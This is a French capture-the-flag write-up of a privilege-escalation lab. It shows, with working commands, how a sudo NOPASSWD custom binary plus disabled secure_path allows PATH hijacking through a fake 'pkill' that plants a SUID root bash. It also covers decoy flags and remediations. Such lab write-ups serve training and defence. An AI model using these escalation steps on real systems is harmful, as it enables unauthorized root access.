# Trickster #2

- **Catégorie :** privesc
- **Difficulté :** hard (1999 pts)
- **Cible :** `10.10.0.13` (trickster, hostname `jotunheim`)
- **Objectif :** récupérer le `root.txt` (escalade de privilèges)
- **Pré-requis :** accès `loki` (SSH) obtenu lors de Trickster #1
- **Flag :** `EPI{********}`

> Fidèle au personnage jusqu'au bout : le `/root/root.txt` est un **dernier leurre**
> (« If only that was so easy >:) »), et le vrai flag est planqué chez `alligator` dans
> un dotfile `root:root` au nom moqueur (`.wow-arent-you-the-clever-one`), **découpé
> ligne par ligne** pour piéger le copier-coller. *« I have been falling for way too
> long »* - la réplique de Loki dans le vide temporel de *Loki S1*.

---

## Résumé de la chaîne d'exploitation

```
Accès initial : loki (SSH loopback via tunnel, cf. Trickster #1)
  └─> sudo -l  →  (root) NOPASSWD: /usr/sbin/shutdown  +  !secure_path
        └─> /usr/sbin/shutdown = binaire maison  →  system("pkill ...") (nom relatif)
              └─> !secure_path préserve le PATH de loki  →  PATH hijacking de "pkill"
                    └─> /tmp/pkill malveillant (cp bash SUID)  →  sudo shutdown  →  /tmp/rootbash
                          └─> /tmp/rootbash -p  →  euid=0
                                └─> /root/root.txt = BAIT  →  vrai flag chez alligator
                                      └─> ~alligator/.wow-arent-you-the-clever-one (root:root)
                                            └─> tr -d '\n'  →  flag  🏁
```

---

## Techniques utilisées

- Énumération des privilèges sudo (`sudo -l`) → détection de `!secure_path`
- Analyse d'un **binaire sudo maison** (`strings` sur un ELF exfiltré) → commande à **nom relatif**
- **PATH hijacking** : abus combiné de `!secure_path` (PATH utilisateur conservé) + appel non
  absolu (`pkill`) dans un binaire lancé en root
- Escalade root via **bash SUID** (`cp /bin/bash` + `chmod 4755` + `bash -p`)
- Reconnaissance des **leurres** (`/root/root.txt`) et recherche du vrai flag caché
- Chasse au flag : `grep` récursif, lecture de dotfiles `root:root` inaccessibles au user

## Outils utilisés

`sudo`, `strings`, `bash` (`/dev/tcp` pour l'exfil), `grep`, `tr`

---

## 1. Énumération des droits sudo

Depuis le shell `loki` (SSH via tunnel chisel du #1) :

```bash
sudo -l
```

```
Matching Defaults entries for loki on jotunheim:
    env_reset, mail_badpass, !secure_path

User loki may run the following commands on jotunheim:
    (root) NOPASSWD: /usr/sbin/shutdown
```

**Deux détails décisifs :**

1. **`(root) NOPASSWD: /usr/sbin/shutdown`** - on lance ce binaire **en root, sans mot de
   passe**. `/usr/sbin/shutdown` n'est pas le vrai `shutdown` système (voir étape 2).
2. **`!secure_path`** - normalement sudo **réinitialise le `PATH`** à une valeur sûre
   (`/usr/sbin:/usr/bin:...`). Le `!` **désactive** cette protection → **le `PATH` de loki
   est conservé** pendant l'exécution du binaire root. C'est la porte ouverte au **PATH
   hijacking**, à condition que le binaire appelle une commande par un **nom relatif**.

---

## 2. Analyse du binaire `/usr/sbin/shutdown`

Le binaire est un ELF maison (root:root, world-readable). Pas de `file` sur la cible → on
l'inspecte avec `strings` (ou on l'exfiltre vers Kali via `/dev/tcp`) :

```bash
strings /usr/sbin/shutdown
```

Chaînes révélatrices : `geteuid`, `system`, **`pkill -kill apachectl`**. Source confirmé
plus tard dans `/root/scripts/shutdown/shutdown.c` :

```c
#include <stdlib.h>
#include <unistd.h>
int main() {
    if (geteuid() == 0) {
        system("pkill -kill apachectl");   // ← "pkill" : nom RELATIF
    }
    return 0;
}
```

**Vulnérabilité :** `system("pkill ...")` lance `/bin/sh -c "pkill ..."`, qui résout
`pkill` **via le `PATH`**. Le binaire tourne en **root** (sudo) et - grâce à `!secure_path`
- avec **notre `PATH`**. Si on place un `pkill` malveillant en tête de `PATH`, **c'est lui
qui s'exécute en root**.

> Règle : un binaire privilégié ne doit **jamais** appeler une commande par son nom court.
> Il faut un chemin absolu (`/usr/bin/pkill`) - et ne pas faire confiance au `PATH` hérité.

---

## 3. Exploitation - PATH hijacking

On forge un faux `pkill` qui dépose un **bash SUID root**, on le met en tête de `PATH`,
puis on déclenche le binaire sudo :

```bash
# 1) faux "pkill" (exécuté en root par shutdown)
cat > /tmp/pkill <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x /tmp/pkill

# 2) /tmp en tête de PATH (conservé car !secure_path)
export PATH=/tmp:$PATH

# 3) déclenchement : shutdown (root) appelle "pkill" → notre script
sudo /usr/sbin/shutdown

# 4) vérification
ls -la /tmp/rootbash
# -rwsr-xr-x 1 root root ... /tmp/rootbash
```

Le bit **SUID root** (`s`) est posé par notre `pkill` exécuté en root.

---

## 4. Élévation

```bash
/tmp/rootbash -p
```

Le flag `-p` empêche bash de dropper l'euid root du binaire SUID :

```bash
id
# uid=1000(loki) gid=1000(loki) euid=0(root) groups=1000(loki)
```

**`euid=0` suffit** pour lire tout fichier root - inutile de forcer un `uid=0` complet.

---

## 5. Le dernier leurre - `/root/root.txt`

```bash
cat /root/root.txt
```

```
If only that was so easy >:)
```

**Bait.** Un `grep` récursif du flag sur tout le FS le confirme : le format `EPI{...}`
n'apparaît **nulle part en clair** dans `/root`.

```bash
grep -raoE 'EPI\{[^}]{5,60}\}' / 2>/dev/null
```

→ ne remonte que `/home/loki/user.txt` (le flag du #1). Le vrai `root.txt` est **ailleurs
et déguisé**.

---

## 6. Le vrai flag - dotfile piégé chez `alligator`

Fidèle au thème du troll, le flag est planqué dans le **home d'`alligator`**, dans un
fichier caché appartenant à **`root`** (donc invisible/illisible pour tout le monde sauf
root) au nom narquois :

```bash
ls -la /home/alligator
# -r-------- 1 root root 48 Jul 23 13:42 .wow-arent-you-the-clever-one
```

```bash
cat /home/alligator/.wow-arent-you-the-clever-one
```

```
E
P
I
{I_H4V3_
B33n_f4lL1ng_
F0r_WAY_t00_
L0ng}
```

Dernière malice : le flag est **découpé ligne par ligne** pour saboter un simple
copier-coller. On recolle en supprimant les retours à la ligne :

```bash
tr -d '\n' < /home/alligator/.wow-arent-you-the-clever-one; echo
```

```
EPI{********}
```

*« I have been falling for way too long »* - Loki tombant sans fin dans le vide temporel. 🏁 **Challenge validé (root).**

> Astuce de recherche : pour trouver ce type de flag, il faut penser aux fichiers
> **`root:root` dans les homes d'autres users** et aux **noms de dotfiles moqueurs**
> (`.wow-*`, `.nice-try`, etc.), que seul root peut lire. Un `find / -user root -name '.*'
> -not -path '/root/*' 2>/dev/null` les met en évidence.

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais désactiver `secure_path` dans sudo** : `!secure_path` laisse l'utilisateur
  contrôler le `PATH` d'un binaire lancé en root - c'est l'ingrédient central du PATH
  hijacking. Garder le `secure_path` par défaut (chemins système figés).
- **Un binaire privilégié doit toujours appeler ses commandes par chemin absolu**
  (`/usr/bin/pkill`) et réinitialiser son environnement (`PATH`, `IFS`…). Ne jamais
  utiliser `system()`/`popen()` avec un nom relatif dans du code SUID/sudo.
- **N'accorder aucun binaire maison en `sudo NOPASSWD`** sans audit : ici un simple
  `shutdown` bricolé offre un RCE root trivial. Appliquer le moindre privilège.
- **Surveiller la création de binaires SUID inattendus** (`/tmp/rootbash`) via
  `auditd`/AIDE et un `find / -perm -4000` régulier.
- **Ne pas laisser traîner de fichiers `root:root` dans les homes utilisateurs** :
  même illisibles pour l'user, ils trahissent une gestion de secrets hasardeuse ; un
  secret ne doit pas être « caché par l'obscurité » mais correctement cloisonné.
- **Nettoyage post-exploitation** : `rm /tmp/rootbash /tmp/pkill`.
